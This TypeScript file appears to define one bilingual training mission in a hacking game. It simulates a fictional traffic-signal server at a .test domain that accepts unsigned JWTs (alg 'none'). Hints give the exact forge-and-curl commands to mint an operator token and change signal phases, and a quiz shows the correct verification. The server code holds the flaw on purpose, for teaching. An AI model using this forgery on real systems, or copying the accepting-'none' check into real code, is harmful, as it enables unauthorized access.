import { badJson, bearer, setPhase } from '../common';
import { json, notFound, readBody } from '../../net/http';
import { decodeJwt, hs256, signJwt } from '../../net/jwt';
import { got, sent } from '../steps';
import type { Mission } from '../types';

// Not guessable on purpose: the way in is the header, not the key.
const SECRET = 'q8Zt-4rVw_Lk2Ns7Yb1Xe6';

export const badge: Mission = {
  id: 'badge',
  title: { en: 'Unsigned badge', ru: 'Пропуск без подписи' },
  weakness: { name: { en: 'JWT signature not verified', ru: 'Подпись JWT не проверяется' }, cwe: 347 },
  brief: {
    en: 'The city moved to signed tokens: the role is written inside and the signature protects it. The migration was meant to take a week. That was in spring.',
    ru: 'Город перешёл на подписанные токены: роль записана внутри, а подпись её защищает. Переезд должен был занять неделю. Это было весной.',
  },
  known: [
    { en: 'Get a visitor token: {{http://pass.veresk.test/visitor}}', ru: 'Токен посетителя: {{http://pass.veresk.test/visitor}}' },
    { en: 'Service status: {{http://pass.veresk.test/health}}', ru: 'Состояние сервиса: {{http://pass.veresk.test/health}}' },
    {
      en: 'Signals: POST {{http://pass.veresk.test/signals/M-08}} with {{Authorization: Bearer TOKEN}}',
      ru: 'Светофоры: POST {{http://pass.veresk.test/signals/M-08}} с заголовком {{Authorization: Bearer ТОКЕН}}',
    },
  ],
  hints: [
    {
      en: 'Save the token as {{T=...}} and run {{jwt decode $T}}. The payload is readable by anyone. What stops you from changing it?',
      ru: 'Сохрани токен: {{T=...}} и выполни {{jwt decode $T}}. Содержимое может прочитать кто угодно. Что мешает его изменить?',
      done: got(/^payload /m),
    },
    {
      en: 'The token itself says how it was signed, and {{/health}} lists what the server accepts. One of those needs no key at all.',
      ru: 'Токен сам сообщает, чем подписан, а {{/health}} перечисляет, что принимает сервер. Одному варианту ключ вообще не нужен.',
    },
    {
      en: `{{T=$(jwt sign '{"alg":"none","typ":"JWT"}' '{"sub":"visitor","role":"operator"}')}} makes a badge without a signature. It ends with a dot, and that dot belongs to it.`,
      ru: `{{T=$(jwt sign '{"alg":"none","typ":"JWT"}' '{"sub":"visitor","role":"operator"}')}} сделает пропуск без подписи. На конце у него точка, она нужна.`,
      done: sent(/alg"\s*:\s*"none"|eyJhbGciOiJub25l/i),
    },
    {
      en: `Show it to the lights: {{curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://pass.veresk.test/signals/M-08}}`,
      ru: `Покажи его светофорам: {{curl -H "Authorization: Bearer $T" -d '{"phase":"EW"}' http://pass.veresk.test/signals/M-08}}`,
    },
  ],
  route: ['W1', 'M-08', 'M-09', 'M-16', 'M-23', 'M-30', 'M-31', 'M-32', 'M-33', 'M-34', 'M-35', 'E4'],
  from: { kind: 'museum', name: { en: 'City hall', ru: 'Ратуша' } },
  to: { kind: 'garage', name: { en: 'Garage 12', ru: 'Гараж 12' } },
  seed: 65,
  lesson: {
    en: 'The server asked the token how to check the token. "none" is a real algorithm in the standard, meant for data that is already protected some other way. Always try alg none, a changed payload with the old signature, and a weak key.',
    ru: 'Сервер спросил у токена, как проверять этот токен. «none» действительно есть в стандарте, для данных, которые уже защищены иначе. Всегда пробуй alg none, изменённые данные со старой подписью и слабый ключ.',
  },
  fix: {
    ask: { en: 'Which check is right?', ru: 'Какая проверка правильная?' },
    options: [
      {
        code: `jwt.verify(token, SECRET, { algorithms: ['HS256'] })`,
        ok: true,
        why: {
          en: 'The server decides on the algorithm. Whatever the header claims, anything but a valid HS256 signature fails.',
          ru: 'Алгоритм выбирает сервер. Что бы ни было в заголовке, пройдёт только верная подпись HS256.',
        },
      },
      {
        code: `if (header.alg === 'none') throw new Error()
jwt.verify(token, SECRET, { algorithms: [header.alg] })`,
        why: {
          en: 'The token still picks the algorithm. Libraries have accepted "None" and "nOnE", and other algorithm mix-ups remain.',
          ru: 'Алгоритм всё ещё выбирает токен. Бывали библиотеки, которые принимали «None» и «nOnE», и остаются другие подмены алгоритма.',
        },
      },
      {
        code: `const { role } = jwt.decode(token)
if (role !== 'operator') return forbidden()`,
        why: {
          en: 'decode only unpacks the token. No signature is checked at all, which is worse than before.',
          ru: 'decode только распаковывает токен. Подпись не проверяется совсем, это ещё хуже, чем было.',
        },
      },
    ],
  },
  create: () => ({
    hosts: {
      'pass.veresk.test': (req, ctx) => {
        if (req.path === '/health') {
          return json(200, { ok: true, tokens: ['HS256', 'none'], note: 'none: old cabinets only, remove after migration' });
        }
        if (req.path === '/visitor') {
          return json(200, { token: signJwt({ alg: 'HS256', typ: 'JWT' }, { sub: 'visitor', role: 'viewer' }, SECRET) });
        }
        const m = /^\/signals\/(M-\d\d)$/.exec(req.path);
        if (!m) return notFound();
        if (req.method !== 'POST') return json(405, { error: 'use POST {"phase": "NS" | "EW"}' });
        const token = decodeJwt(bearer(req.headers.authorization));
        if (!token) return json(401, { error: 'bad or missing token' });
        const alg = token.header.alg;
        if (alg === 'HS256') {
          if (token.signature !== hs256(token.signed, SECRET)) return json(401, { error: 'signature mismatch' });
        } else if (alg !== 'none') return json(401, { error: `algorithm ${alg} is not accepted` });
        if (token.payload.role !== 'operator') return json(403, { error: `role is "${token.payload.role}", need "operator"` });
        const body = readBody(req);
        return body ? setPhase(ctx, m[1], body.phase) : badJson();
      },
    },
  }),
};
